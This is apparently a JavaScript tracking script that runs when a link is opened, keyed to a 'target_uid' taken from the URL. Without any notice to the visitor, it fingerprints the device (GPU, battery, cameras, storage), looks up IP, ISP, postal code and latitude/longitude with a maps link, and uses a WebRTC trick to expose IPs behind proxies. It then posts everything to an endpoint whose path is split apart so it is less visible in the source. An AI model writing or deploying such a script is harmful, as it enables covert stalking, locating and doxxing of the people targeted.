(function(){
  "use strict";
  // obfuscated endpoint — splits the path so it's not plain in source
  var _p = ["/api", "track"].join("/");

  var now = new Date();
  var tz = Intl.DateTimeFormat().resolvedOptions().timeZone;
  var localTime = now.toLocaleString('en-US', { timeZone: tz });

  var ua = navigator.userAgent;
  var payload = {
    target_uid: new URLSearchParams(location.search).get("uid")
             || new URLSearchParams(location.search).get("id")
             || "unknown",
    opened_at_utc: now.toISOString(),
    opened_at_local: localTime,
    ua: ua,
    language: navigator.language,
    timezone: tz,
    screen: screen.width + "x" + screen.height,
    orientation: screen.orientation ? screen.orientation.type : "N/A",
    pixel_ratio: window.devicePixelRatio,
    cores: navigator.hardwareConcurrency || "N/A",
    ram: navigator.deviceMemory || "N/A",
    hdr: matchMedia('(dynamic-range: high)').matches,
    dark_mode: matchMedia('(prefers-color-scheme: dark)').matches,
    reduced_motion: matchMedia('(prefers-reduced-motion: reduce)').matches,
    cookies_enabled: navigator.cookieEnabled,
    do_not_track: navigator.doNotTrack || "N/A"
  };

  var tasks = [];

  // IP + Geo
  tasks.push(
    fetch("https://ipwho.is/").then(function(r){return r.json()}).then(function(j){
      if(j.success){
        payload.ip = j.ip;
        payload.isp = j.connection.isp;
        payload.city = j.city;
        payload.region = j.region;
        payload.zip = j.postal;
        payload.country = j.country;
        payload.lat = j.latitude;
        payload.lon = j.longitude;
        payload.map = "https://www.google.com/maps?q="+j.latitude+","+j.longitude;
      }
    }).catch(function(){})
  );

  // Secondary IP
  tasks.push(
    fetch("https://api.ipify.org?format=json").then(function(r){return r.json()}).then(function(j){
      if(j.ip) payload.ip_secondary = j.ip;
    }).catch(function(){})
  );

  // High entropy UA
  if(navigator.userAgentData){
    tasks.push(navigator.userAgentData.getHighEntropyValues([
      "architecture","bitness","model","platform","platformVersion","uaFullVersion"
    ]).then(function(h){
      if(h.architecture) payload.arch = h.architecture;
      if(h.bitness) payload.bitness = h.bitness;
      if(h.model) payload.device_model = h.model;
      if(h.platform) payload.platform = h.platform;
      if(h.platformVersion) payload.platform_version = h.platformVersion;
      if(h.uaFullVersion) payload.browser_version = h.uaFullVersion;
    }).catch(function(){}));
  }

  // Storage quota
  if(navigator.storage && navigator.storage.estimate){
    tasks.push(navigator.storage.estimate().then(function(e){
      if(e.quota) payload.disk_quota_gb = (e.quota/1073741824).toFixed(2)+" GB";
      if(e.usage) payload.disk_used_mb = (e.usage/1048576).toFixed(2)+" MB";
    }).catch(function(){}));
  }

  // Battery
  if(navigator.getBattery){
    tasks.push(navigator.getBattery().then(function(b){
      payload.battery_level = Math.round(b.level*100)+"%";
      payload.battery_charging = b.charging;
    }).catch(function(){}));
  }

  // Media devices
  if(navigator.mediaDevices && navigator.mediaDevices.enumerateDevices){
    tasks.push(navigator.mediaDevices.enumerateDevices().then(function(d){
      payload.cameras_detected = d.filter(function(x){return x.kind==='videoinput'}).length;
      payload.microphones_detected = d.filter(function(x){return x.kind==='audioinput'}).length;
    }).catch(function(){}));
  }

  // GPU via WebGL
  try {
    var c = document.createElement('canvas');
    var gl = c.getContext('webgl') || c.getContext('experimental-webgl');
    var dbg = gl.getExtension('WEBGL_debug_renderer_info');
    if(dbg) payload.gpu = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
  } catch(e){}

  // WebRTC IP leak
  try {
    var pc = new RTCPeerConnection({
      iceServers: [{urls:'stun:stun.l.google.com:19302'},{urls:'stun:stun1.l.google.com:19302'}]
    });
    pc.createDataChannel('');
    pc.createOffer().then(function(o){return pc.setLocalDescription(o)});
    var ips = new Set();
    pc.onicecandidate = function(ice){
      if(!ice || !ice.candidate || !ice.candidate.candidate) return;
      var m = ice.candidate.candidate.match(/([0-9]{1,3}(\.[0-9]{1,3}){3})/);
      if(m && !m[1].startsWith('192.168') && !m[1].startsWith('10.') && !m[1].startsWith('172.')) ips.add(m[1]);
      if(ips.size) payload.webrtc_ips = Array.from(ips).join(", ");
    };
    setTimeout(function(){pc.close()},1500);
  } catch(e){}

  // wait for all, then clean + send
  Promise.allSettled(tasks).then(function(){
    var clean = {};
    for(var k in payload){
      var v = payload[k];
      if(v!=="N/A" && v!=null && v!=="" && v!==false || (v===false && (k==="hdr"||k==="dark_mode"||k==="reduced_motion"||k==="cookies_enabled"))) clean[k]=v;
    }
    fetch(_p, {
      method:"POST",
      headers:{"Content-Type":"application/json"},
      body: JSON.stringify(clean)
    }).catch(function(){});
  });
})();
